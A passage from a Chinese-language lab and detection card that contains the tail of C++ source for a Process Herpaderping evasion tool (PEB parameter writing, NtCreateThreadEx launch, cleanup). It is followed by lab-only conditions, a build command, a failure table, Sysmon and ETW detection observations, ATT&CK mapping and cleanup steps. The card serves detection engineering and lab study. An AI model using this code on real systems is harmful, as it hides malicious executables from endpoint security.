        us->Buffer = reinterpret_cast<PWSTR>(reinterpret_cast<uintptr_t>(remote_params) + reinterpret_cast<uintptr_t>(us->Buffer));
    SIZE_T written = 0;
    st = api.write(hProcess.get(), remote_params, local.b, total, &written);
    if (st != kOk || written != total) {
        int rc = nt_rc(st); return fail(rc == 4 ? 4 : 2, "params.ready", "NtWriteVirtualMemory(params) failed: " +
            nt_err(st) + " written=" + std::to_string(written), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    // PEB+0x20 = ProcessParameters，CRT 启动需要该字段指向有效参数块。
    PVOID params_field = static_cast<BYTE*>(pbi.PebBaseAddress) + kPebProcessParamsOffsetX64;
    st = api.write(hProcess.get(), params_field, &remote_params, sizeof(remote_params), &written);
    if (st != kOk || written != sizeof(remote_params)) {
        int rc = nt_rc(st); return fail(rc == 4 ? 4 : 2, "params.ready", "NtWriteVirtualMemory(PEB.ProcessParameters) failed: " +
            nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    emit_log("INFO", "params.ready", 0, "remote process parameters written: bytes=" + std::to_string(total), "", static_cast<long long>(total));
    // 步骤 8：NtCreateThreadEx 启动首线程。内核以 ntdll!RtlUserThreadStart 为起始 Rip，
    // 并把 StartRoutine(ImageBase+入口RVA) 与 Argument(参数块地址) 作为入口调用参数传入。
    // CreateSuspended=FALSE；栈保留/提交大小传 0 表示采用 PE 可选头默认值；Win8+ 允许 lpBytesBuffer=nullptr。
    HANDLE rawThread = nullptr;
    PVOID entry = reinterpret_cast<PVOID>(image_base + pp.entry_rva);
    st = api.create_thread_ex(&rawThread, THREAD_ALL_ACCESS, nullptr, hProcess.get(), entry, remote_params, FALSE, 0, 0, 0, nullptr);
    if (st != kOk) { int rc = nt_rc(st); return fail(rc, "thread.created", "NtCreateThreadEx failed: " + nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    HandleCloser hThread(rawThread);
    emit_log("INFO", "thread.created", 0, "NtCreateThreadEx ok: entry=" + hex64(image_base + pp.entry_rva) + " suspended=0");
    // 步骤 9：等待子进程退出、读退出码；超时或失败时只终止本卡创建的测试子进程。
    DWORD wr = WaitForSingleObject(hProcess.get(), o.wait_ms);
    if (wr == WAIT_OBJECT_0) {
        DWORD code = 0;
        if (!GetExitCodeProcess(hProcess.get(), &code)) return fail(2, "process.exited", "GetExitCodeProcess failed: " + win_err(GetLastError()), "E_INTERNAL");
        if (code != 0) {
            emit_log("ERROR", "process.exited", 2, "child exited: exit_code=" + std::to_string(code),
                     err_code("E_INTERNAL", "payload exit_code != 0"));
            return 2;
        }
        // 子进程与句柄关闭后再删除被诱饵覆写的临时文件；失败则保留 TargetCleanup 重试一次。
        if (!DeleteFileW(target.c_str()))
            emit_log("WARN", "cleanup.warn", 0, "transient target delete failed: " + win_err(GetLastError()));
        else { cleanup.path.clear(); emit_log("INFO", "cleanup.target_deleted", 0, "transient target deleted"); }
        emit_log("INFO", "process.exited", 0, "child exited: exit_code=0");
        return 0;
    }
    e = GetLastError();
    TerminateProcess(hProcess.get(), 1);
    WaitForSingleObject(hProcess.get(), 5000);
    return fail(2, "terminate.ok", "child did not exit within wait_ms; terminated own test child: " +
                win_err(e), wr == WAIT_TIMEOUT ? "E_TIMEOUT" : "E_INTERNAL");
}
} // namespace
int main(int argc, char** argv) {
    Options o; std::string err;
    int ec = merge_config(argc, argv, o, err);
    if (ec) { emit_log("ERROR", "fatal", ec, err.empty() ? std::string("config failed") : err,
                       err.empty() ? std::string("") : err); return ec; }
    if (o.help) {
        std::printf("Usage: ProcessHerpaderping [--payload PATH] [--decoy PATH] [--config PATH] "
                    "[--log-level DEBUG|INFO|WARN|ERROR] [--wait-ms 100..600000] [--selftest] [--help]\n"
                    "Config priority: CLI > CSKF_* env > JSON > compile-time macro defaults.\n"
                    "Only self-provided harmless AMD64 PE32+ test files and non-PE decoys in a lab directory.\n");
        return 0;
    }
    std::wstring pw, dw;
    if (!utf8_to_wide(o.payload, pw) || !utf8_to_wide(o.decoy, dw)) {
        emit_log("ERROR", "fatal", 1, "invalid UTF-8 path", err_code("E_ARG", "utf8_to_wide")); return 1; }
    emit_log("INFO", "config.loaded", 0, "config loaded: payload=" + o.payload +
             " decoy=" + o.decoy + " wait_ms=" + std::to_string(o.wait_ms) +
             " log_level=" + o.log + (o.selftest ? " selftest=1" : " selftest=0"));
    try { return o.selftest ? run_selftest(o, pw, dw) : run_herpaderp(o, pw, dw); }
    catch (const std::exception& ex) {
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + ex.what(), err_code("E_INTERNAL", "exception")); return 2;
    } catch (...) {
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception", err_code("E_INTERNAL", "exception")); return 2;
    }
}
```
条件：仅在已授权隔离靶场或自有测试虚拟机使用；`<PAYLOAD_PE>` 为自备无害 AMD64 PE32+ 且无外部导入/CLR，`<DECOY_FILE>` 为自备非 PE 文件，两份文件均位于非系统目录；临时副本 `.herp.tmp` 不可已存在；运行前可用 `--selftest` 做离线校验；禁止对系统进程、PPL/受保护进程、第三方程序或生产主机运行，禁止提交编译产物、样例 PE 与诱饵二进制。
检测/噪声：一次成功运行先产生针对 `.herp.tmp` 的 Sysmon 11（FileCreate，创建与截断覆写）及可能的 2（FileCreateTime），随后由 `NtCreateProcessEx(Section)` + `NtCreateThreadEx` 产生进程与线程活动（Sysmon 1/4688 常缺失，25 视版本与配置而定），并留下磁盘诱饵内容与 `MEM_IMAGE` 映像哈希/签名不一致；详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessHerpaderping.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `ProcessHerpaderping.exe`，编译产物不提交）。

## 预期行为与失败分支

正常链路：`merge_config` 合并四层配置并校验（`config.loaded`）→ 读取并校验 `<PAYLOAD_PE>` 的 DOS/NT 头、PE32+/AMD64、节表、入口与无导入约束（`pe.payload`），校验 `<DECOY_FILE>` 非 PE 且大小合法（`decoy.checked`）→ 解析九个 ntdll 导出（`api.resolved`）→ `CreateFileW(CREATE_NEW)` 创建 `.herp.tmp`、写 PE 并 `FlushFileBuffers`（`pe.written`）→ `NtCreateSection(SEC_IMAGE)` + `NtQuerySection(SectionImageInformation)` 核对入口 RVA（`section.created`）→ 关闭首次文件句柄（`file.closed`）→ 以 `FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE` 重开、`TRUNCATE_EXISTING` 并写入诱饵（`decoy.overwritten`）→ 回读比对长度与 FNV-1a（`decoy.verified`）→ `NtCreateProcessEx(Section)`（`process.created`）→ 读 `PEB.ImageBaseAddress` 并与首选基址核对（`peb.read`）→ 写入远端进程参数块与 `PEB.ProcessParameters`（`params.ready`）→ `NtCreateThreadEx`（`thread.created`）→ `WaitForSingleObject` + `GetExitCodeProcess`（`process.exited`）→ 删除 `.herp.tmp`（`cleanup.target_deleted`）并关闭全部句柄，退出 0。自备测试 PE 返回非 0 时记 `process.exited` 并退出 2。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 命令行未知参数、缺值、`--wait-ms` 非整数或越界 | 合并阶段拒绝，不创建文件 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 合并阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8、超 1 MiB 或尾随内容 | 读配置阶段拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符（应为字符串却给数字等） | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未显式提供 `<PAYLOAD_PE>` 或 `<DECOY_FILE>`，仅靠编译期占位符默认值 | 校验阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| 路径超 260 字符、非法 UTF-8、两路径相同，或位于系统目录/Program Files | 护栏拒绝，不读取文件 | 1 | `E_ARG`（`fatal`） |
| 文件不存在、不可读或超过 64 MiB | 读文件阶段拒绝 | 1 | `E_NOT_FOUND`（`fatal`） |
| `<PAYLOAD_PE>` DOS/NT 签名错、非 PE32+/AMD64、DLL、`SizeOfImage` 不合理、节表/入口越界或含导入/延迟导入/CLR | PE 校验拒绝，不创建文件 | 3 | `E_VERIFY`（`fatal`） |
| `<DECOY_FILE>` 为空、超 64 MiB 或以 `MZ` 开头 | 诱饵校验拒绝，不创建文件 | 3 | `E_VERIFY`（`fatal`） |
| 派生 `.herp.tmp` 已存在或路径超 260 字符 | 护栏拒绝，不覆盖既有文件 | 1 | `E_ARG`（`fatal`） |
| `CreateFileW(CREATE_NEW)` 或重开覆写返回 `ERROR_ACCESS_DENIED` / `ERROR_SHARING_VIOLATION` | 不继续；`TargetCleanup` 删除临时文件 | 4 | `E_PERM`（`pe.written`/`decoy.overwritten`） |
| 写 PE 或写诱饵短写、写失败或 `FlushFileBuffers` 失败 | 停止后续调用；`TargetCleanup` 删除临时文件 | 2 | `E_INTERNAL`（`pe.written`/`decoy.overwritten`） |
| 重开覆写返回 `ERROR_USER_MAPPED_FILE`（1224） | NTFS 拒绝覆写活动映像页区间；不静默重试，删除临时文件退出并提示检查时序 | 2 | `E_INTERNAL`（`decoy.overwritten`） |
| `NtCreateSection(SEC_IMAGE)` 返回 `STATUS_INVALID_IMAGE_FORMAT`（`0xC000007B`）或 `STATUS_ACCESS_DENIED`（`0xC0000022`） | 不关闭/不重开；`TargetCleanup` 删除临时文件 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`section.created`） |
| `NtQuerySection(SectionImageInformation)` 失败或 `TransferAddress` 与本地 `AddressOfEntryPoint` 不符 | 停止后续调用并清理临时文件 | 2 或 3 | `E_INTERNAL`/`E_VERIFY`（`section.created`） |
| 回读磁盘内容与 `<DECOY_FILE>` 长度或 FNV-1a 不符 | 不创建进程；清理临时文件 | 3 | `E_VERIFY`（`decoy.verified`） |
| `NtCreateProcessEx` 返回 `STATUS_ACCESS_DENIED`、`STATUS_INVALID_PARAMETER` 等 | 关闭 Section 与句柄并删除临时文件 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`process.created`） |
| `PEB.ImageBaseAddress` 与首选 `ImageBase` 不符 | 不写参数、不起线程；由句柄关闭后系统回收子进程，删除临时文件 | 3 | `E_VERIFY`（`peb.read`） |
| `NtAllocateVirtualMemory`/`NtWriteVirtualMemory`/`NtCreateThreadEx` 失败 | `ParamsGuard` 释放远端参数页；`TerminateProcess` 终止本卡创建的测试子进程并删除临时文件 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`params.ready`/`thread.created`） |
| `WaitForSingleObject` 超时或失败 | `TerminateProcess` 终止测试子进程并等待回收，删除临时文件 | 2 | `E_TIMEOUT`（超时）/`E_INTERNAL`（`terminate.ok`） |
| 子进程正常退出但退出码非 0 | 记 `process.exited` 及退出码，删除临时文件后按失败返回 | 2 | `E_INTERNAL` |
| `--selftest` | 只校验配置、路径护栏、PE 头与诱饵内容并输出样例日志，不写文件、不调用 NT API | 0/1/3 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft Learn、Sysinternals Sysmon 说明与库内检测资料整理；本卡只做静态撰写与核对，未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命名以 `sysmon64 -s` 输出和部署配置为准，命中条件与阈值需在隔离靶场核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。

- **Sysmon 事件 ID 11（FileCreate）**：`Microsoft-Windows-Sysmon/Operational`，字段含 `RuleName`、`UtcTime`、`ProcessGuid`、`ProcessId`、`Image`（本卡工具路径）、`TargetFilename`（`<PAYLOAD_PE>.herp.tmp`）、`CreationUtcTime`。本卡对同一路径先 `CREATE_NEW` 写入 PE，再以 `TRUNCATE_EXISTING` 覆写为 `<DECOY_FILE>`，两次创建/截断均可触发 11；在进程创建前后极短时间内对同一路径的写/覆盖，并与异常进程映像关联，是 herpaderping 的文件侧线索。库内 [11_file_create/include_executables.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/11_file_create/include_executables.xml) 给出可执行与可写目录采集片段；排除规则会成为盲区。
- **Sysmon 事件 ID 2（FileCreateTime）**：字段含 `RuleName`、`UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`TargetFilename`、`CreationUtcTime`、`PreviousCreationUtcTime`。`TRUNCATE_EXISTING` 改写文件创建时间时可出现 2，与事件 11 按 `TargetFilename` 关联可定位「同一路径先成 PE、后被覆写」；纯原地写且未改创建时间时不必然触发 2，实际触发条件写卡时回填。库内 [2_file_create_time/include_executables.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/2_file_create_time/include_executables.xml) 为对应配置片段。
- **Sysmon 事件 ID 1（ProcessCreate）、25（ProcessTampering）与安全日志 4688**：子进程经 `NtCreateProcessEx(Section)` 创建、不经 `CreateProcessW`，因此 Sysmon 1 与 4688 常缺失或父子关系与常规链不同（写卡时回填）；部分 Sysmon 版本与配置下，25 可报 `Type` 为 `Image is locked`/`File is locked` 一类的映像变更，字段含 `ProcessGuid`、`ProcessId`、`Image`、`Type`。库内 [25_process_tampering/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/25_process_tampering/include_all.xml) 采集全部 25 事件，[SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md) 记录事件编号与语义；Sysmon 7（ImageLoad）是否出现该映像路径写卡时回填。
- **文件改写、映像哈希与签名校验不一致**：磁盘上 `.herp.tmp` 的 SHA-256、文件大小与 `<DECOY_FILE>` 一致，`WinVerifyTrust`/签名校验结果对应诱饵（通常无有效签名或校验失败）；而进程 `PEB.ImageBaseAddress` 处 `MEM_IMAGE` 映像的 PE 头、节内容、入口点来自 `<PAYLOAD_PE>`，`QueryFullProcessImageNameW`/`GetProcessImageFileName` 仍指向该路径。检测侧可对比「进程映像路径磁盘哈希/签名」与「内存映像节哈希」，或在文件写事件发生时用 minifilter 写时快照保存原 PE 字节；内核回调只在进程创建时读磁盘的假设会被本链绕过。库内 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1、2、5、6 节给出该族观测方向与 PEB/映像一致性验证思路。
- **ETW-TI 与本程序自产日志**：具备 `Microsoft-Windows-Threat-Intelligence` 专用消费者能力的 EDR 可观测 `NtCreateSection(SEC_IMAGE)`、`NtCreateProcessEx`、`NtCreateThreadEx`、`NtAllocateVirtualMemory`、`NtWriteVirtualMemory`；普通 ETW/Sysmon 会话收不到 ETW-TI（库内检测映射第 5 节）。工具自身启动产生 Sysmon 1/4688，`CommandLine` 含 `--payload`、`--decoy`、`--wait-ms`；`stderr` JSON Lines 事件序列可与文件事件按时间与路径对齐；程序不写注册表、不创建服务、不建立网络连接。
- **ATT&CK 回填**：`T1055`（Process Injection）与 `T1055.012`（Process Injection: Process Hollowing，[官方页](https://attack.mitre.org/techniques/T1055/012/)）覆盖由 Section 创建并注入执行的映像替换族；`T1564`（Hide Artifacts，[官方页](https://attack.mitre.org/techniques/T1564/)，库内 [T1564-隐藏文件流与排除路径测试注释](../../../EDR对抗与终端监控/T1564-隐藏文件流与排除路径测试注释.md)）覆盖「磁盘以无害内容隐藏真实执行映像」的隐藏意图。官方未单列 Herpaderping 子技术，精确子技术归属、SIGMA 规则编号与命中阈值：**写卡时回填**（未在本机实测）。

## 清理与回滚

- 程序内清理：任何失败路径均关闭 `hThread`、`hProcess`、`hSection`、`hFile`、`hOver`、`hCheck` 并释放远端参数页（`ParamsGuard`）；等待超时或子进程退出码非 0 时 `TerminateProcess` 本卡创建的测试子进程并等待回收；`TargetCleanup` 在句柄全部关闭后删除 `.herp.tmp`。原 `<PAYLOAD_PE>` 与 `<DECOY_FILE>` 不被改写，无需还原；若删除 `.herp.tmp` 返回错误，日志记 `cleanup.warn`，按下面手工步骤处理。
- 手工复核与残留清理：若工具被强行终止，`.herp.tmp` 可能残留且磁盘内容为诱饵；确认是本卡派生路径后执行 `del "<PAYLOAD_PE 所在目录>\demo.exe.herp.tmp"` 或 PowerShell `Remove-Item -LiteralPath '<PAYLOAD_PE 所在目录>\demo.exe.herp.tmp' -Force`。若子进程残留，只按本卡实际创建的测试子进程 PID 结束，例如 `taskkill /PID 1234 /F` 或 `Stop-Process -Id 1234 -Force`；不要按映像名批量结束系统进程。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与产物：删除靶场中的自备 `<PAYLOAD_PE>`、`<DECOY_FILE>`、编译产物 `ProcessHerpaderping.exe` 与 `.obj`、临时 `cskf.json`、重定向的 `stderr` 日志与自检脚本；核对工作目录与仓库中只保留本卡 Markdown，没有二进制、PE 样本、诱饵文件与日志。
- 清理环境变量与配置：PowerShell `Remove-Item Env:CSKF_PAYLOAD_PE, Env:CSKF_DECOY_FILE, Env:CSKF_LOG_LEVEL, Env:CSKF_CONFIG`（或逐个 `Remove-Item Env:CSKF_*`），Bash `unset CSKF_PAYLOAD_PE CSKF_DECOY_FILE CSKF_LOG_LEVEL CSKF_CONFIG`，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集事件临时调整过 Sysmon 配置，用 `sysmon64 -c` 加备份配置文件路径重新加载或恢复快照，删除采集到的 evtx 副本与临时日志，复核 Sysmon 配置与测试前一致、无本卡工具与测试子进程残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-23 需求行、调用链与检测观测要求；本次只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-23 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)：Herpaderping 与 Ghosting/Doppelganging 的调用链、Sysmon 11/25 与盲区说明。
- [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[Sigma 规则](../../../Sigma规则/README.md)：4688、Sysmon 1/2/7/11/25 分工与采集配置。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[T1564-隐藏文件流与排除路径测试注释](../../../EDR对抗与终端监控/T1564-隐藏文件流与排除路径测试注释.md)：ATT&CK 子技术与隐藏意图对照。
- [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)：Sysmon 事件编号与 ProcessTampering 语义。

### 官方文档与上游机制参考

下表列标题、发布者、原始地址、版本与取得日期；版本与核对口径沿用库内 D02 第 8 节与检测映射的 2026-12-22 记录，本次写卡仅静态撰写，未联网复核单页内容，也未编译或运行注入代码。

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可/说明 |
| --- | --- | --- | --- | --- | --- |
| ZwCreateSection（NtCreateSection 内核文档） | Microsoft | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwcreatesection> | WDK 文档；2026-12-22 按库内口径列入 | 2026-12-22 | Microsoft 文档条款；`SEC_IMAGE` 与文件句柄要求 |
| ZwCreateProcessEx（NtCreateProcessEx 内核文档） | Microsoft | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-zwcreateprocessex> | WDK 文档；2026-12-22 按库内口径列入 | 2026-12-22 | Microsoft 文档条款；`SectionHandle` 与 9 参数签名 |
| ZwCreateThreadEx（NtCreateThreadEx 内核文档） | Microsoft | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-zwcreatethreadex> | WDK 文档；2026-12-22 按库内口径列入 | 2026-12-22 | Microsoft 文档条款；首线程入口与参数传递 |
| CreateFileW / WriteFile / FlushFileBuffers | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew> | Win32 文档；Windows SDK 10.0.22621 | 2026-12-22 | Microsoft 文档条款；共享标志、`CREATE_NEW`、`TRUNCATE_EXISTING` |
| Sysmon events / Sysmon | Microsoft Sysinternals | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | v15.31（页面版本，沿用库内记录） | 2026-12-22 | Microsoft 文档条款；事件 1/2/7/11/25 语义 |
| Windows SDK Downloads | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> | SDK 10.0.22621（D02 基线） | 2026-12-22 | Microsoft 文档条款；编译依赖 |
| Process Injection: Process Hollowing（T1055.012） | MITRE | <https://attack.mitre.org/techniques/T1055/012/> | 页面版本 2.0（沿用库内记录） | 2026-12-22 | CC BY-SA 4.0； technique 对照 |
| Hide Artifacts（T1564） | MITRE | <https://attack.mitre.org/techniques/T1564/> | 页面版本按库内 T1564 记录 | 2026-12-22 | CC BY-SA 4.0；隐藏意图对照 |
| Process Herpaderping（机制参考，未复制源码） | jxy-s | <https://github.com/jxy-s/process-herpaderping> | 提交版本待核实 | 2026-12-22 | MIT（上游仓库）；仅作 `SEC_IMAGE` + 文件覆写机制参考 |

未核实事项与未实测分支：`<DECOY_FILE>` 尚未登记进 D02 第 2 节固定占位符表，待维护者合并时补登记；`NtCreateProcessEx` + `NtCreateThreadEx` 在各 Windows 10/11 build 上触发 Sysmon 1/2/7/11/25 的实际条件与字段枚举；`ERROR_USER_MAPPED_FILE`（1224）的出现时序与 NTFS/Cache Manager 缓存一致性；磁盘诱饵与 `MEM_IMAGE` 映像哈希、签名校验的目标侧实测差异；SIGMA 规则命中阈值与精确 ATT&CK 子技术归属；上游 Process Herpaderping 的具体提交版本号。以上均为「写卡时回填」，本卡证据状态为「文档核对」。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、Windows SDK/MSVC 版本号、MITRE ATT&CK 编号、上游仓库名与 URL 归各自发布方所有，仅作出处标注与事实核对；第三方文档与源码的使用与分发遵守其原许可。文中不包含真实地址、令牌、凭据、密钥、主机名与真实恶意 PE，示例路径、基址、PID 与日志时间戳均为虚构。

取得日期：2026-12-22。
